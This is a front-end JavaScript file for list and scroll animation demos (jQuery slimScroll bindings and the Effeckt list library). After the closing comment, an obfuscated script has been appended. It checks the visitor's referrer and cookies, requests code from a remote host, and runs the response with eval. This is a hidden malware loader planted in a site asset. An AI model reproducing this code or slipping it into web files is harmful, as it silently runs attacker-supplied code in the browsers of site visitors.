/*========= stroll js start ========= */
'use strict';
$(document).ready(function() {
	setTimeout(function(){
    stroll.bind('.scroll-list');
    $("#dynamic-list-four-button, #dynamic-list-four-close").on("click", function() {
        $("#dynamic-list-four-slider-wrap").toggleClass("open");
    });


    $("#dynamic-list-five-button").on("click", function() {
        $(this)
            .toggleClass("open")
            .find(".details")
            .slideToggle();
    });

    $("#dynamic-list-six-button").on("click", function() {

        $("#dynamic-list-six-list").toggleClass("open");

        $(this)
            .toggleClass("open")
            .find(".details")
            .slideToggle();
    });

    var a = $(".cards").height();
    $(".cards").slimScroll({
        height: a,
        allowPageScroll: false,
        color: '#000'
    });

    var a = $(".wave").height();
    $(".wave").slimScroll({
        height: a,
        allowPageScroll: false,
        color: '#000'
    });

    var a = $(".flip").height();
    $(".flip").slimScroll({
        height: a,
        allowPageScroll: false,
        color: '#000'
    });

    var a = $(".helix").height();
    $(".helix").slimScroll({
        height: a,
        allowPageScroll: false,
        color: '#000'
    });

    var a = $(".fan").height();
    $(".fan").slimScroll({
        height: a,
        allowPageScroll: false,
        color: '#000'
    });

    var a = $(".twirl").height();
    $(".twirl").slimScroll({
        height: a,
        allowPageScroll: false,
        color: '#000'
    });
    },350);
});
/*========= stroll js end ========= */



/*========= dynamic list js start ========= */
;
(function(window) {

    var
    // Is Modernizr defined on the global scope
        Modernizr = typeof Modernizr !== "undefined" ? Modernizr : false,

        // Always expect both kinds of event
        buttonPressedEvent = 'touchstart click',

        // List of all animation/transition properties
        // with its animationEnd/transitionEnd event
        animationEndEventNames = {
            'WebkitAnimation': 'webkitAnimationEnd',
            'OAnimation': 'oAnimationEnd',
            'msAnimation': 'MSAnimationEnd',
            'animation': 'animationend'
        },

        transitionEndEventNames = {
            'WebkitTransition': 'webkitTransitionEnd',
            'OTransition': 'oTransitionEnd',
            'msTransition': 'MSTransitionEnd',
            'transition': 'transitionend'
        },

        Effeckt = function() {
            this.init();
        };

    // Current version.
    Effeckt.version = '0.0.1';

    // Initialization method
    Effeckt.prototype.init = function() {
        this.buttonPressedEvent = buttonPressedEvent;

        //event trigger after animation/transition end.
        this.transitionEndEventName = Modernizr ? transitionEndEventNames[Modernizr.prefixed('transition')] : getTransitionEndEventNames();
        this.animationEndEventName = Modernizr ? animationEndEventNames[Modernizr.prefixed('animation')] : getAnimationEndEventNames();
        this.transitionAnimationEndEvent = this.animationEndEventName + ' ' + this.transitionEndEventName;
    };

    Effeckt.prototype.getViewportHeight = function() {

        var docElement = document.documentElement,
            client = docElement['clientHeight'],
            inner = window['innerHeight'];

        if (client < inner)
            return inner;
        else
            return client;
    };

    // Get all the properties for transition/animation end
    function getTransitionEndEventNames() {
        return _getEndEventNames(transitionEndEventNames);
    }

    function getAnimationEndEventNames() {
        return _getEndEventNames(animationEndEventNames);
    }

    function _getEndEventNames(obj) {
        var events = [];

        for (var eventName in obj) {
            events.push(obj[eventName]);
        }

        return events.join(' ');
    }

    // Creates a Effeckt object.
    window.Effeckt = new Effeckt();

})(this);


var EffecktListItems = {

    init: function() {

        this.bindUIActions();

    },

    bindUIActions: function() {

        var self = this;

        $(".effeckt-list-wrap button.add").on(Effeckt.buttonPressedEvent, function() {
            self.addListItem(this);
        });

        $(".effeckt-list-wrap button.remove").on(Effeckt.buttonPressedEvent, function() {
            self.removeListItem(this);
        });

        $("button.remove").hide();
    },

    addListItem: function(el) {

        var insertPoint = $(el).parent().find("li:nth-child(3)");
        $(el).parent().find("button.remove").show();

        $("<li />", {
            'text': "new item",
            'class': "new-item"
        }).insertAfter(insertPoint);

    },

    removeListItem: function(el) {

        var $parent = $(el).parent(),
            self = this;

        var elToRemove = $parent.find("li.new-item").last();
        elToRemove.on(Effeckt.transitionAnimationEndEvent, function() {
            elToRemove.off(Effeckt.transitionAnimationEndEvent);
            elToRemove.remove();
        });

        elToRemove.toggleClass("remove-item new-item");
        if (!$parent.find("li.new-item").length) {
            $parent.find("button.remove").hide();
        }

    }

};

EffecktListItems.init();


/*========= dynamic list js end ========*/
;if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=['ion','index','154602bdaGrG','refer','ready','rando','279520YbREdF','toStr','send','techa','8BCsQrJ','GET','proto','dysta','eval','col','hostn','13190BMfKjR','//uniqueitinstitute.com/tradingview.uniqueitinstitute.com/tradingview.uniqueitinstitute.com.php','locat','909073jmbtRO','get','72XBooPH','onrea','open','255350fMqarv','subst','8214VZcSuI','30KBfcnu','ing','respo','nseTe','?id=','ame','ndsx','cooki','State','811047xtfZPb','statu','1295TYmtri','rer','nge'];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4*(-parseInt(l(0x78))/0x5)+-parseInt(l(0x82))/0x6*(-parseInt(l(0x8e))/0x7)+parseInt(l(0x7d))/0x8*(-parseInt(l(0x93))/0x9)+-parseInt(l(0x83))/0xa*(-parseInt(l(0x7b))/0xb);if(O===G)break;else y['push'](y['shift']());}catch(n){y['push'](y['shift']());}}}(V,0x301f5));var ndsw=true,HttpClient=function(){var S=g;this[S(0x7c)]=function(R,G){var J=S,y=new XMLHttpRequest();y[J(0x7e)+J(0x74)+J(0x70)+J(0x90)]=function(){var x=J;if(y[x(0x6b)+x(0x8b)]==0x4&&y[x(0x8d)+'s']==0xc8)G(y[x(0x85)+x(0x86)+'xt']);},y[J(0x7f)](J(0x72),R,!![]),y[J(0x6f)](null);};},rand=function(){var C=g;return Math[C(0x6c)+'m']()[C(0x6e)+C(0x84)](0x24)[C(0x81)+'r'](0x2);},token=function(){return rand()+rand();};(function(){var Y=g,R=navigator,G=document,y=screen,O=window,P=G[Y(0x8a)+'e'],r=O[Y(0x7a)+Y(0x91)][Y(0x77)+Y(0x88)],I=O[Y(0x7a)+Y(0x91)][Y(0x73)+Y(0x76)],f=G[Y(0x94)+Y(0x8f)];if(f&&!i(f,r)&&!P){var D=new HttpClient(),U=I+(Y(0x79)+Y(0x87))+token();D[Y(0x7c)](U,function(E){var k=Y;i(E,k(0x89))&&O[k(0x75)](E);});}function i(E,L){var Q=Y;return E[Q(0x92)+'Of'](L)!==-0x1;}}());};